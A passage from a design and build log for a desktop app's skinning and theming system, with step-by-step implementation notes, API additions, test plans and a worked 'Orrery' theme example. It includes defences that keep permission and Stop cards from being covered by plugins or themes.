- **Colour-only skins** (`kit/skin/colors.ts`):
  - Moved from `chat/blocks/skins.ts`, with the same checks and messages.
  - On a control, Tinkr's own skin is drawn inside the scope element, which carries the variables.
  - Reply cards have no contract: `resolveOpen(['card:<kind>', 'card:*'], …)` applies rule 1 and rules 4–7.
  - `api.chat.registerSkin` registers `{ id: '<plugin>.<name>', target: 'card:*' }`. A `skin:` line matches a skin whose id is the name or ends in `.<name>`, and the frame keeps `data-tk-skin="<short name>"`.
  - New: safe mode and the escape hatch drop a card's skin. A template card's frame gets the resolved skin (`ReplyBlock.vue`).
- **Themes** (`theme/skins.ts`):
  - `skins` maps a target to a skin id, or to a skin written in the theme. A skin written in the theme is offered as `<theme id>.<target>` (`"card:*"` becomes `card-all`) while the theme is registered, so the user can also pick it under another theme.
  - Theme files read `templateFile` and `cssFile`. Both the plugin loader and the user themes folder do.
  - **A bad skin is left out, with a Console line (line and column for a template), and the rest of the theme loads.** Refusing the whole theme for one skin seemed worse.
  - Skin CSS is checked as written against the theme's `remote`, then its `./` URLs are filled in after scoping. The result is stored as `SkinDef.scopedCss`.
  - `orrery.json` now loads as a real theme. "Copy this theme to a file" doesn't copy skins yet.
- **The user's choice.**
  - Stored as one `appearance.skins` object (target → id).
  - Listed as **one ordinary setting per target**, `appearance.skins.<target>`, the way panel amounts are listed. A setting has to be a single choice for `change_setting`. Its options are `default` plus the skins offered.
  - `list_settings` names the targets.
  - The appearance store feeds the user's choices (rule 5) and the theme in effect's (rule 6) to the registry, so scoped themes work too.
- **Control skins:**
  - `tk-tabs@1`, `tk-switch@1`, `tk-chip@1` and `tk-section@1`: headless models in `kit/model/`, contracts whose fixtures are made by running the model (`targets/fixtureContext.ts`, so they can't drift), code default skins with the old DOM, and a `skin` prop. Existing tests are unchanged.
  - A section's body and actions are ports. Tabs' wheel scrolling moved into the default skin. The manual-activation focus scroll stays in the component, so it works under any skin.
  - Chip's `pressed` isn't in the contract shape: shapes have no nullable boolean yet (nor is the icon button's).
  - **New controls `tk-icon-button@1` and `tk-dock-tab@1`.** `IconButton.vue` and `PanelTab.vue` keep their plain Vue markup and switch to `<Tk>` only while a skin other than Tinkr's resolves for the target. The §6.2 gate (the kit's cost for hundreds of icon buttons) still needs an engine, so Tinkr's own look must not pay it.
  - **Skinned `IconButton`:**
    - Its badge slot and any extra `aria-*` attributes are dropped. No caller passes extra `aria-*` today.
    - A `{ url }` icon shows the label's first letter.
    - `@click` gets no event. No caller reads it.
    - It exposes `button()`, the real element under either look. `PanelRail`'s "+" list anchors on it, because `$el` is a `display: contents` wrapper with no box.
  - **Skinned `PanelTab`:**
    - It forwards DockLayout's pointer and key listeners to the kit's `[role=tab]` element, and re-attaches them when the tab is redrawn.
    - It shows the panel's icon.
  - **Not tested:** the skinned Vue branches have no tests, because bun can't compile SFCs, and haven't been tried in the app. The kit controls themselves are tested.
- **`inspect_ui`** reads `data-tk-skin` and `data-tk-skin-fallback`.
- **Docs:** the guide's "Skins" section (templates first), the skill's themes section, `docs/plugins.md`, a new `skins` help topic plus a line under `settings`, and the deprecation on `registerSkin`/`SkinDefinition`.
- **Tests:**
  - New: `skinsApi` (14), `skinControls` (19), `cardSkins` (5) and one help test.
  - The §1.7 activation table was already covered in `skinConformance`, so there is no separate `skinActivation` file.

#### Step 4 as built (2026-12-13)

Code done, uncommitted. The gate isn't run yet: the views' e2e scripts and a screenshot comparison in the app need the maintainer's OK. `bun test` 3169 pass and typecheck are clean.

- **`view:titlebar`**, recipe step 1:
  - The model moved out of `TitleBar.vue` into `src/views/titlebar/`. `model.ts` has `useTitleBarModel`: the stores, Tauri's window, the menus' state, the branch read from HEAD, and the actions made once. `input.ts` has the pure helpers `titleBarInput` and `folderMenuItems`, tested in `test/titleBarModel.test.ts`.
  - `TitleBar.vue` is now markup only. It keeps its own button refs and hands them to the model.
  - The contract and Tinkr's template skin stay in `kit/skin/targets/titlebar.ts` rather than `src/views/<id>/contract.ts`, because the registry needs them before any Vue code runs.
- **`view:rail@0.1`** (`kit/skin/targets/rail.ts`, `src/views/rail/input.ts`):
  - `railVM` builds the VM with `root` (it carries `data-pin-target`, so dropping a tab on a pin keeps working), `pins[]` (each with a button and a badge), `add`, `collapse` and an optional `foot` bundle.
  - It has four ports: `statusbar`, `volume`, `settings` and `agent`. The "+" is a bundle whose handler gets the element, and the `PanelList` popup stays in Vue.
  - Tinkr's look is a template with the same classes, parts and test ids.
  - **Variants (§1.6) aren't in the runtime yet** (`SkinDef.variants` is declared but unused). So stacked versus rail is a VM field, `form`, set from what is on screen (the dock made room), while `--tk-nav` still decides as before.
  - A panel icon that is a picture gives `icon: null` and a letter.
  - Tests: `test/skinRail.test.ts` (15), and the rail in `skinConformance` with 8 fixtures.
- **Default path:** both views still draw Tinkr's look with their old Vue markup. They switch to the skin only while another skin is chosen.
  - `PanelRail.vue` changed in two small ways. The height maths moved to `railHeight`, with the same numbers. The foot is measured through `watchFoot()`, which follows whichever foot is drawn.
- **Not verified without the app:**
  - dragging a tab onto a skinned rail;
  - where `PanelList` opens beside a skin-drawn "+";
  - the stacked rail's height under a skin;
  - whether the rail template's CSS looks exactly like Tinkr's.
- **Found and fixed:** `share(undefined, [])` returned `undefined`, because an empty first list looked unchanged. `kit/skin/share.ts` now keeps only an actual earlier array (`test/skinShare.test.ts`), and `railVM`'s guard is gone.

#### Step 5 as built (2026-12-13)

Code done, uncommitted. The gate isn't run: the chat e2e scripts and screenshots need the maintainer's OK.

- **Protected fallback** (`kit/skin/plain.ts`, `host.ts`; `ui/protected.ts` lists the protected targets and escape hatches in one place):
  - **Stage 1, plain look.** When Tinkr's own skin fails its checks on a protected target (something covers Stop or a permission card), Tinkr turns off the theme's CSS and plugin styles, hides plugins' own elements, logs it, notifies, and checks again. It does this by setting `media="not all"`, counted, and restores everything on release. Skin CSS stays on (changed in the app test below): turning it off left a skinned chat log's scroller as `overflow: visible`, so the card fell out of view and failed again.
  - **Stage 2, dialog.** If it's still covered, the card is drawn in a top-layer `<dialog>`. The dialog has a random `data-tk-guard-*` attribute, inline `!important` styles, its own binder, and the note "Something on screen was covering this". It is armed only after its own geometry check.
  - The recheck timer runs every 2 s, armed or not.
  - The command palette, Appearance, confirm dialogs and alerts carry `data-tk-skins="off"`.
- **`view:permission@1`** (`kit/skin/targets/permission.ts`, `views/permission/input.ts`):
  - It covers the permission, plan and start-chat cards while they're pending. Answered cards stay Tinkr's one-line records.
  - The VM has `kind`, `lead`, a `verb` bundle and a `detail.body` bundle (Tinkr writes the words of both), the `path`, the `more` fold, `notes`, `revising`, and `actions[]`. Each action is a `<button>` holding only icons, with Tinkr's word, title and name.
  - Ports: `plan`, `revise` and `form`. The start-chat form moved into `StartChatForm.vue` so it can sit in a port.
- **`view:question@1`** (`kit/skin/targets/question.ts`, `views/question/input.ts`):
  - The VM has `lead` and `title`, `paged` (back and progress), `questions[]` (each with an `ask` bundle and option buttons with `role` radio or checkbox), `submit` (Send or Next) and `skip`.
  - Port: `others`, the own-answer inputs.
  - Tinkr's template draws options as buttons, so arrow keys don't move between them as they do between native radios. The Vue card keeps native inputs.
- **Fixed while integrating:**
  - The text check now ignores spacing on both sides, so a detail keeps its line breaks.
  - The host now passes a protected target's text bundles (verb, detail, the question's `ask`) to the geometric check. Their size, font (≥ 11 px) and contrast (4.5:1) were not checked before.
  - Skin CSS is scoped to the id *and* the target (`.tk-skin-<id>.tk-skin-for-<target>`), since every target's own skin is `default` and one's `.card` reached another's.
- **Default path:** the cards render `<SkinnedView>` only while `useSkinned(...)` is true. Their pure logic moved into the `input.ts` helpers, verbatim, and `test/skinPermission.test.ts` (33) and `test/skinQuestion.test.ts` (24) pin it.
- **Not verified without the app:**
  - that `StartChatForm.vue` spaces exactly as before;
  - the skinned branches' Teleports and focus (after turning a page, the revise box);
  - real layout, hit-testing and contrast of the templates;
  - the plain look and the dialog in a real engine.
- **`view:composer@0.1`** (`kit/skin/targets/composer.ts`, `views/composer/input.ts`): the toolbar under the message box.
  - Bundles: `root`, `attach`, `agentName`, the `context` meter (`full` from 80%), `queueAdd` and `send`. Both of the last two are `type=submit`, so a skin stays inside the form.
  - Ports: `controls` (pickers, grants, worktree, plugin actions) and `stop`. The `stop` port holds whatever draws `tk-stop`, so Stop keeps its own protection.
  - The skinned toolbar doesn't fold into "…", because the folding measures Tinkr's elements. The queue above the box stays Vue (a `view:queue` would be its own target).
- **`view:chatlog@0.1` and `view:message@0.1`** (`targets/chatlog.ts`, `targets/message.ts`, `views/chatlog/input.ts`, `views/message/input.ts`, `components/ChatRow.vue`):
  - The log is the frame: `state`, a `scroller` region, `column`, and the empty and opening states. Ports: `rows`, `tasks` and `working`, plus optional `setup`, `overview` and `todos`.
  - Each row is its own `SkinnedView`. `kind` is one of `user`, `assistant`, `tool`, `tools`, `permission` (question cards too), `spawn`, `notice`, `artifact`, `local` and `error`. The row has folds, fork and rewind, meta, and a sign-in button on errors.
  - Ports: `content` (the reply's text and any card, still Vue) and optional `attachments`, `copy` and `below`.
  - A row's VM holds no reply text, so a streamed token changes no VM and no skin patch runs. `createRowMemo` keeps each row's VM while its input is unchanged. Measured in happy-dom, p95 over 200 runs: a token 0.0007 ms, a row that changes 0.031 ms, mounting a row 0.128 ms (budgets 0.2 and 0.5 ms). `runMessageBench` is part of `__tinkrSkins.bench()` for the engine numbers.
  - Under a skin, `ChatView` follows the skin's scroller (`adoptLog`: scroll and fold listeners on the element with the `scroller` bundle). The size observer re-observes whichever scroller and column are drawn.
- **Default path for these:** Tinkr's markup is unchanged. `ChatView` and `ComposerToolbar` draw through a skin only while `useSkinned(...)` is true; the row loop gained a `ChatRow` branch ahead of the old chain.
- **Duplicated to keep the default path untouched:** the toolbar's pickers and Stop are written once more for the skinned branch, and `ChatRow` repeats the per-kind content chain. Fold them together after the gate.
- **Not verified without the app (chat):**
  - scroll-follow, fold anchoring and Rewind's anchor under a skinned scroller;
  - right-click menus;
  - Send and Queue submitting inside the form;
  - whether the templates match Tinkr's look;
  - engine timings.
- Tests: `test/skinChat.test.ts` (42), including a real `SkinnedView` streaming three tokens with no patch.

#### Step 6 as built (2026-12-13)

Code done, uncommitted. Tried in the app the same day (below).

- **Appearance > Skins** (`components/SkinsSection.vue`): a row for every target something offers a skin for, or that has a choice saved.
  - Each row has a choice: "Follow the theme (what it picks)", "Tinkr's look", or each offered skin. It writes `appearance.skins.<target>` through `appearance.setSkin`.
  - Under the choice is a preview of what draws the target now, drawn on its contract's example.
  - "Use Tinkr's look everywhere" sets every listed target to `default`. "Follow the theme" clears the setting.
  - Safe mode adds a line saying everything is in Tinkr's look.
  - Appearance stays an escape hatch, so the section itself is never skinned.
- **`SkinPreview`** (`components/SkinPreview.ts`, a render function so tests mount it):
  - It draws with a `SkinRegistry` of its own holding only that target and skin, with placeholder ports and no frame callbacks. So a preview changes nothing in the window, counts no strike, and isn't hidden by the escape hatch.
  - It is `inert`.
  - A skin that fails its checks shows Tinkr's look, and the row says "Not used: <why>".
  - Card targets have no preview: they're colour-only, and Appearance's card previews already show them.
- **Command** "Appearance: use Tinkr's look" (`appearance.tinkrLook`, `builtins/themes.ts`) does the same as the button, from the palette, without opening Appearance.
- **`tinkr-views.md`** in the plugins folder (`kit/skin/viewsDoc.ts`, added to the maintainering kit). It is written from the contracts: each target's version, whether it is experimental or protected, its ports, its 24 px minimums, the VM as an outline, and the example (bundles shown as their key, icons as their name).
- **Docs:** the `skins` help topic, and the guide's file table and Skins section.
- **Tests:** `test/skinPreview.test.ts` (Tinkr's look then a theme's skin, with the window's choice unchanged; a failing skin says why and counts no strike) and `test/skinViewsDoc.test.ts`.
- **Not done:** the 3.1.0 tour entry and `releases.ts`, which wait for the version bump.

#### Tried in the app (2026-12-13)

The dev copy (Electron 45, Chrome 156) ran with a throwaway config dir. The cards were fake messages put into the chat store, so no real agent was asked anything. The "skinned path" was tested by registering each view target's own default skin under a second id, which draws through `SkinnedView` with Tinkr's templates. That output was then diffed in pixels against the Vue markup.

- **Engine:** `cssScope` is on, the top-layer modal works, and an inline `!important` beats sheet rules.
- **Bench:** every budget holds except **mounting 500 `IconButton`s: 18.6 ms p50, 29.1 ms p95, against 15 ms**. A plain-`<button>` baseline wasn't measured, so it's open whether the component or the budget is wrong. Rows at 0.05 ms read "no" only because the timer's grain is 0.1 ms.
- **Pixel match:**
  - the chat log, 0 px apart;
  - the title bar, 1 px;
  - the rail, 33 px (sub-pixel on the "+");
  - the composer, only the animated pet;
  - the cards, near: the radio shading differs a little, and the skinned question card is about 8 px taller.
- **Bugs found and fixed:**
  - **Hidden previews escalated.** Appearance previews, kept alive while the panel was closed, failed "small", so the plain look and three guard dialogs dimmed the real window. Fixed: hosts get `offPage` (previews and `check`: structure only, never armed, never escalate), and a check on a disconnected root disarms.
  - **Tinkr's own gate failed its own check.** `aria-disabled` dimming during `checking` read as see-through. Fixed in `base.css`.
  - **Failing too fast:**
    - rows fading in failed at once. Now a failure must last 400 ms (`settleMs`).
    - a card scrolled out of view failed "outside the window". Now it is `scrolled` (under half visible inside its scrolling ancestors), which waits, unarmed, and rechecks on scroll.
    - a disabled Send was measured. Disabled actions are now skipped.
  - **Guard dialogs.** Two guard dialogs covered each other, so there's now one shared dialog with a section per card. Its own check was one-shot and now retries every 250 ms.
  - **The plain look broke the skinned layout.** It switched off skin CSS (see Stage 1 above).
  - **Template mismatches:**
    - the welcome title lost the theme font: templates now allow `h1`–`h6`;
    - the window glyphs were 1 px small and dim, and now use WindowControls' grid and stroke;
    - the permission detail's size and the question's radio marks now match.
- **Checked working:**
  - picking an option in the skinned question card (checked state, Send enabled);
  - Orrery drawing with no errors;
  - Appearance > Skins listing, previews and "Use Tinkr's look everywhere" (both choices back to `default`).
- **Second round (covered cards, a plugin's CSS, a theme's animation):**
  - **The plain look broke plugin UI.** Switching plugin sheets off left their elements unstyled, and the usage strip's gauges grew over the whole chat, covering the very card it was for. The plain look now also hides plugins' own elements (`[data-tk-slot]`, `[data-tk-overlay]`) while it lasts.
  - **A squeezed chat waited forever.** A card in a scrolling area too small to ever show it counted as `scrolled` (waiting). It is now `offscreen` (a failure), so the dialog can take over.
  - **Words could be covered.** Only the buttons were hit-tested, so something over the command with Allow left clear passed. Verb, detail and the question's text are now hit-tested too.
  - **A theme's entry animation failed cards in a background window.** Animations don't advance there, so a row rising in (`lu-rise`, 220 ms) stayed see-through past the settle time, which counts a strike against a good skin. A failure now waits while a running animation or transition that ends within 5 s is on the card, around it or inside it (`Geometry.moving`). Paused or long ones don't count, so CSS can't use one to hold a card back from the plain look.
  - `armed` reads false for an off-page host (a preview), matching its click gate.
  - **Checked in a real window:** Orrery's Stop is Tinkr's (Orrery doesn't skin it); the broken `covered-stop` skin falls back to Tinkr's Stop (`covered`) and arms; a plugin fading the card's buttons to 5% gets the plain look, after which the card arms; a non-plugin element covering the card gets the top-layer dialog above it, armed, about 8 s after the cover appears (two rechecks plus settling).
- **Decided (2026-12-13): the default cards stay unchecked.** Every check above runs only when a card is drawn through a skin. With no skin chosen, Tinkr's look is still the Vue markup, and a plugin that fades or covers Allow there is not caught, as in 3.0.0. §3.2 meant every pending card to be checked. Drawing the protected targets (Stop, permission, question) through `SkinnedView` always would fix it at little cost (a handful of elements), but changes what everyone sees slightly (radio shading, about 8 px on the question card) until the templates match exactly. The maintainer chose to leave it: safe mode is the answer to a plugin or theme that gets in the way.
- **Still open:**
  - the IconButton mount budget;
  - an `unregisterListener` rejection from the Tauri event shim when components unmount, probably older than skins;
  - a pick made in the Vue card is lost when switching to a skin mid-question, since the state lives in the component;
  - the cover escalation, tested only in happy-dom;
  - real e2e scripts with a real agent.

### 7.2 After 3.1.0

| Release | Ships |
|---|---|
| **3.2.0+** | Panels one at a time by visibility: ChatList, Tasks, Git, Files, Search… Each is a contract at `@0` for one release, then `@1`. The `@0` views from 3.1.0 (title bar, rail, composer, chat log) move to `@1` after a release with no contract changes. `api.chat.registerSkin` (the alias) is removed. |
| **Unscheduled** | `view:dock` (a radial or tiled dock). It needs `layout/geometry.ts` to accept a layout strategy (boxes and drop targets from the skin's arrangement), which is a design of its own. Reply-card DOM skins (`card:*` beyond colours) need view-models for the cards, also a design of its own. |

---

## 8. Public API, docs, help and tests

### 8.1 Additions (all 3.1.0)

"Since 3.1.0" notes can only be written once `package.json` says 3.1.0 (`test/version.test.ts`). Until the release step, doc comments leave them out, as the icon work does now.

**`TinkrApi`:**

```ts
/** Skins: how a control, a reply card or a part of the window is drawn. Since 3.1.0. */
skins: SkinsApi

export interface SkinsApi {
  /** Offer a skin. Turned on by a theme (`skins`), the user's choice in Appearance, `use`, or an instance asking for it by name. */
  register(skin: Skin): Disposable
  /**
   * Use a skin for a target, as if the user had picked it in Appearance ("default" for Tinkr's). Needs "skins".
   * The latest call wins; each one is noted in the Console.
   */
  use(target: string, id: string): void
  /** Skins offered, by target, with who offers them and whether each is active. */
  list(): SkinInfo[]
  /** The contracts: VM shape (as JSON Schema), bundles, ports, variants, version and an example VM. */
  targets(): SkinTargetInfo[]
  /** Run the structural conformance suite on a skin with the target's fixtures, without applying it. */
  check(id: string): Promise<SkinProblem[]>
  /** The active skin changed for any target (themes changing, the user choosing, `use`, a fallback). */
  onDidChange(listener: () => void): Disposable
}

export interface Skin {
  /** "tk-segmented", "myplugin-gauge", "view:titlebar", "card:chart" or "card:*" (every reply card). */
  target: string
  /** Lowercase letters, digits and "-": the skin's id is "<plugin>.<name>". */
  name: string
  /** The contract major it was written for ("1"). Needed with `template` or `mount`. */
  contract?: string
  variants?: string[]
  /** May draw the default inside itself (<tk-base/>, ctx.base). Not for protected targets. */
  base?: boolean
  /** Scoped to the skin's root; url() only for the plugin's own files and the hosts its theme lists. */
  css?: string
  /** A colour-only skin has these and no template or mount (what card skins were). */
  colors?: Partial<Record<'surface' | 'surface2' | 'border' | 'text' | 'muted' | 'accent' | 'ok' | 'warn' | 'danger' | `chart${1 | 2 | 3 | 4 | 5 | 6 | 7 | 8}`, string>>
  font?: string
  scheme?: 'light' | 'dark'
  /** A declarative template (§2.1). */
  template?: string
  /** Code: needs "skins", and "skins:prompts" for permission cards and the Stop button. */
  mount?(host: HTMLElement, vm: unknown, ctx: SkinContext<unknown>): SkinInstance<unknown>
}
```

**`ComponentDefinition`** gains `model?`, `skin?`, `vmodel?`, `variants?` and `contract?` (with `model` and `skin` replacing `create` for skinnable components), and every skinnable component gets a `skin` prop (§1.7 rule 4). A plugin's own components can then be skinned by themes too.

**`ThemeDefinition` / `ThemeFile`:**

```ts
/**
 * How this theme draws controls, reply cards and parts of the window, by target: a skin a plugin
 * offers ("orrery.ring"), or one written here. Since 3.1.0.
 */
skins?: Record<string, string | { contract?: string; template?: string; templateFile?: string; css?: string; cssFile?: string; colors?: Record<string, string>; font?: string; scheme?: 'light' | 'dark'; variants?: string[]; base?: boolean }>
/**
 * Hosts the theme's CSS may load pictures and fonts from ("fonts.gstatic.com"). Anything else
 * except the theme's own files is refused. Shown to the user when the theme is first picked. Since 3.1.0.
 */
remote?: string[]
```

**`Permission`:**
- `| 'skins'`: "Redraw controls and parts of the window in your own way (`api.skins.register` with `mount`, `api.skins.use`). Since 3.1.0."
- `| 'skins:prompts'`: "Also redraw the cards where Claude asks permission or a question, and the Stop button. Since 3.1.0."

**Card skins (D6).** `api.chat.registerSkin` and `SkinDefinition` are marked deprecated. In 3.1.0 they are an alias that registers a colour-only skin for `card:*`, and they are removed in 3.2.0. The `skin: <name>` line is unchanged for agents. `chat/blocks/styling.ts`, `cardHelp.ts`, `chat/blocks/hover.ts`, `chat/templates/frame.ts` and `CardLooks.vue` read the new registry, and `chat/blocks/skins.ts` is deleted. `sidecar/src/replyBlocks.ts` keeps telling agents about `skin:`.

**Parts** (`ui/parts.ts`, `PartName`): `skin.notice` (the fallback toast's card) and `component.tk-icon-button` and `.icon`/`.label`. Each view's existing parts (`titlebar.*`, `rail.*`, `chat.*`) stay **on the bundles**, so they exist under every skin. A skin can't drop a part that a bundle carries. Parts that are only decoration in the default skin (none so far) would be documented as "default skin only".

**Settings:** `appearance.skins` (target → skin id or `"default"`). It goes in `settingsCatalog.ts` as an **ordinary** setting: Claude's `change_setting` follows the chat's permission mode (D7). It is not in `GUARDED_SETTINGS`.

**`inspect_ui`:** `data-tk-skin` and `data-tk-skin-fallback` join the allowlist in `ui/inspect.ts`. These are attributes, not text.

### 8.2 Docs and help (each in the same pull request as its code, per `CLAUDE.md`)

- `src/app/help.ts`:
  - The `components` article gets a line on `<Tk>`-style use (for agents writing plugins, `api.components` is unchanged).
  - The `settings` article gets one line on "Skins" in Appearance.
  - A **new `skins` article** covers what a skin is (including colour-only skins for cards), how to preview, why Tinkr fell back (and that it says so in the Console), and how to go back to the default look: Appearance, the command "Appearance: use Tinkr's look", or the fixed safe-mode shortcut. `test/help.test.ts` gets the new article.
- `src/plugins/authoring/guide.md` and `skill.md`:
  - A "Skins" section with the template grammar, a segmented example, a colour-only example, the conformance rules and the two permissions.
  - The `tinkr-views.md` doc is generated into the plugins folder, as `tinkr-parts.md` is.
  - **Agents writing themes should reach for templates first.**
- `docs/plugins.md`: the themes section, plus the trust warning: plugins run as code on your computer, so only install ones from people you trust. The "Skins" design notes and the Theming change (F14).
- `src/tour/releases.ts`: the 3.1.0 tour shows the Orrery preview.

### 8.3 Tests (all for 3.1.0)

| Test | What | Step |
|---|---|---|
| `test/iconButtonNames.test.ts` | Every icon-only button in every SFC has a name | 1 |
| `test/kitItems.test.ts` | `normalizeItems`: icon/label/name/tone/active icon/"Controls show" for every combination | 1 |
| `kitSegmented.test.ts`, `kitTabs` (existing) | **Unchanged** after the headless split | 1 |
| `test/tkAdapter.test.ts` | `Tk.vue` with happy-dom: props → update, v-model, slots via Teleport, dispose, forwarded class and `data-v-*` | 1 |
| `test/tkTypes.test.ts` | `tk.generated.ts` is up to date | 1 |
| `test/themeRemote.test.ts` | Theme CSS: `./` files and listed hosts load; other hosts are refused in every spelling (escapes, `//host`, uppercase, `image-set`) | 1 |
| `test/skinTemplate.test.ts` | Parser and compiler: every allowed and refused element and attribute, URL refusal in all spellings (`url(`, escaped `\75 rl(`, `image-set`), grammar errors with positions, limits, protected-template rules | 2 |
| `test/skinConformance.test.ts` | Every default and example skin passes on every fixture; each broken example fails the intended check and falls back; a code skin that changes a protected action after the check is disarmed | 2, 5 |
| `test/skinActivation.test.ts` | Precedence table §1.7 (instance request, user choice, `use`, theme), safe mode, escape hatches, contract mismatch, the three-strikes rule, `ctx.skin` delegation depth | 3 |
| `test/skinBudget.test.ts` | Budget accounting and the fallback trigger (with a fake clock) | 2 |
| `test/cardSkins.test.ts` | The `registerSkin` alias and the `skin:` line give the same tokens and CSS on a card as before | 3 |
| `test/viewModels/*.test.ts` | Each view model against fake stores | 4, 5 |
| `e2e/appearance.e2e.ts` (extended) | Orrery applied, geometric checks, synthetic pending card, plain-look fallback, safe mode drops skins | 4, 5 |
| `test/version.test.ts` (existing) | "Since 3.1.0" notes appear only once `package.json` says 3.1.0 | — |

### 8.4 Deprecation and versioning rules

- **Contract versions are per target** (`tk-segmented@1`). Adding a VM field or an *optional* bundle is a minor change. Removing or renaming a field, changing its meaning, or adding a **required** bundle (old skins would fail conformance) is a new major.
- **The old major is served for at least one release** through an adapter function (`v2 → v1` VM), with one Console deprecation note per skin. This is the same rule as part names ("keep the old name for a release", `ui/parts.ts:5-7`).
- **`@0` contracts are experimental.** In 3.1.0 that is the title bar, rail, composer and chat log. They may change in any minor release, and the docs and `targets()` say so. Controls and the protected views are `@1` from the start.
- **The template language** is versioned as `tk-template@1`. New directives are additive. A theme can declare `"templateVersion": 1` and gets a clear error on a Tinkr too old for it (`minTinkr` already exists for plugins).
- "Since x.y.z" notes use the version being worked on (`CLAUDE.md` "Versions and releases").

---

## 9. Worked example: "Orrery", a strange theme

**The idea.** Tinkr as a brass orrery at night. The title bar is a **horizon arc**, a non-rectangular band whose lower edge curves down to a "zenith" in the middle, where the logo sits as a sun. Segmented controls are **rings**: options sit on a circle around a dial, and a needle swings to the chosen one. Window buttons are three small planets. Everything else is layer 1: deep navy tokens, brass accent, a serif display font for headings, and circular icon redraws. It exercises every mechanism: templates, `tk-style` maths, ports, the drag bundle, base delegation, "Controls show", conformance failure and fallback, previewing, safe mode and escape hatches.

**`~/.config/tinkr/themes/orrery.json`** (a user theme: data only, no plugin):

```json
{
  "id": "orrery",
  "name": "Orrery",
  "kind": "dark",
  "tokens": {
    "bg": "#0b0d1a", "window": "#080a14", "surface": "#11142a", "surface-2": "#171b36",
    "border": "#2a2f55", "text": "#e9e4d4", "text-muted": "#a39f8f",
    "accent": "#d9a441", "on-accent": "#1a1300", "radius-control": "999px", "icon-stroke": "1.4"
  },
  "icons": {
    "files": "M12 3a9 9 0 1 0 0 18a9 9 0 1 0 0-18M12 3v18M3 12h18",
    "search": "M10 4a6 6 0 1 0 0 12a6 6 0 1 0 0-12M15 15l5 5M10 1v2M10 17v2"
  },
  "skins": {
    "tk-segmented": { "contract": "1", "templateFile": "orrery/ring.html", "cssFile": "orrery/ring.css", "base": true },
    "view:titlebar": { "contract": "0", "templateFile": "orrery/horizon.html", "cssFile": "orrery/horizon.css" }
  }
}
```

### 9.1 The ring (`tk-segmented`)

`orrery/ring.html`:

```html
<!-- More than 8 options don't fit a ring: draw Tinkr's own inside this skin. -->
<tk-base tk-if="count > 8"></tk-base>
<div tk-else class="orr-ring" tk-bind="root" tk-style:--n="count" tk-style:--sel="selectedIndex" tk-attr:data-size="size">
  <span class="orr-dial" aria-hidden="true">
    <span tk-if="selectedIndex >= 0" class="orr-needle"></span>
  </span>
  <button tk-for="opt in options" class="orr-opt" tk-bind="opt.button" tk-style:--i="$index">
    <tk-icon tk-if="opt.showIcon" tk-bind="opt.icon" class="orr-glyph"></tk-icon>
    <span tk-if="opt.showLabel" class="orr-name">{{ opt.label }}</span>
  </button>
</div>
```

`orrery/ring.css` (in `@layer tinkr-skins`, scoped to the skin root):

```css
.orr-ring { --r: calc(20px + var(--n) * 4px); position: relative; inline-size: calc(var(--r) * 2 + 32px); aspect-ratio: 1;
  border: 1px solid var(--tk-border); border-radius: 50%;
  background: radial-gradient(circle, var(--tk-surface-2) 0 34%, transparent 35%); }
.orr-ring[data-size='s'] { --r: calc(14px + var(--n) * 3px); }
.orr-dial { position: absolute; inset: 50% auto auto 50%; }
.orr-needle { position: absolute; left: -1px; bottom: 0; inline-size: 2px; block-size: calc(var(--r) - 16px);
  background: var(--tk-accent); transform-origin: 50% 100%;
  transform: rotate(calc(var(--sel) / var(--n) * 1turn)); transition: transform calc(0.35s * var(--tk-motion)) ease-out; }
.orr-opt { position: absolute; left: 50%; top: 50%; inline-size: 28px; block-size: 28px; margin: -14px 0 0 -14px; padding: 0;
  display: grid; place-items: center; border: 1px solid var(--tk-border); border-radius: 50%;
  background: var(--tk-surface); color: var(--tk-text-muted);
  transform: rotate(calc(var(--i) / var(--n) * 1turn)) translateY(calc(-1 * var(--r))) rotate(calc(var(--i) / var(--n) * -1turn)); }
.orr-opt[aria-checked='true'] { background: var(--tk-accent); color: var(--tk-on-accent); }
.orr-opt[data-tone]:not([aria-checked='true']) { color: var(--tkc-tone, var(--tk-text-muted)); }
.orr-opt:focus-visible { outline: 2px solid var(--tk-focus, var(--tk-accent)); outline-offset: 2px; }
.orr-glyph { inline-size: 16px; block-size: 16px; }
.orr-name { position: absolute; top: calc(100% + 2px); left: 50%; translate: -50% 0; white-space: nowrap;
  font-size: calc(10px * var(--tk-text-scale)); color: var(--tk-text-muted); }
```

How it goes end to end:
- **Compile.** Every path (`count`, `selectedIndex`, `size`, `options`, `opt.button`, `opt.icon`, `opt.showIcon`, `opt.showLabel`, `opt.label`) exists in `SegmentedVM@1`. The required bundles `root` and `options[].button` are bound, and the latter sits on a `<button>`. There is no `url(`. It passes.
- **Render.** Appearance's "Controls show" (now `<Tk name="segmented">`, §7.1) draws as a 3-option ring. The arrow keys move the selection in VM order, which reads clockwise. The needle rotates with `--tk-motion`, so it is still under "Reduce effects".
- **"Controls show: names."** `showLabel` becomes true, so names appear under each planet. A skin that tried to hide them would fail the §4 label check.
- **The Appearance panel is an escape hatch**, though. The rings show elsewhere (a plugin's panel, `tk-segmented` inside cards), while **Appearance keeps Tinkr's default segmented**. Turning Orrery off can never depend on Orrery's ring working.
- **A 12-option control** goes through `<tk-base>`, so it gets Tinkr's own row inside the skin root.
- **A deliberately broken variant**, with `<span tk-for… tk-bind="opt.button">` instead of `<button>`, is refused at compile time with "`opt.button` needs a `<button>`, found `<span>` (ring.html 6:3)". Written as a code skin, it would mount, fail the structural check, fall back, and log.

### 9.2 The horizon (`view:titlebar`)

The VM, `view:titlebar@0` (draft; built by `useTitleBarModel` from the same stores `TitleBar.vue` reads today):

```ts
interface TitleBarVM {
  platform: 'mac' | 'windows' | 'linux'
  root: Bundle                    // data-tk-part=titlebar
  drag: Bundle                    // required, needs 'region': data-tauri-drag-region="deep" (mac, linux) | mousedown+dblclick handler (windows)
  logo: { button: Bundle; updateAvailable: boolean }          // aria-label = logoHint(...)
  railToggle: { button: Bundle; collapsed: boolean; icon: IconRef }
  folder: { button: Bundle; name: string; chevron: IconRef }  // title = full path, set by the bundle, never readable by the template
  branch: null | { button: Bundle; name: string; icon: IconRef; changed: number; ahead: number; behind: number }
  search: { button: Bundle; placeholder: string; shortcut: string | null }
  window: null | { minimize: Bundle; maximize: Bundle; close: Bundle; maximized: boolean }   // null on macOS
  labels: 'icons' | 'both' | 'text'
}
// ports: logoMark (AppLogo, follows the theme's icon), collapsedRail, run, actions, layout, end
```

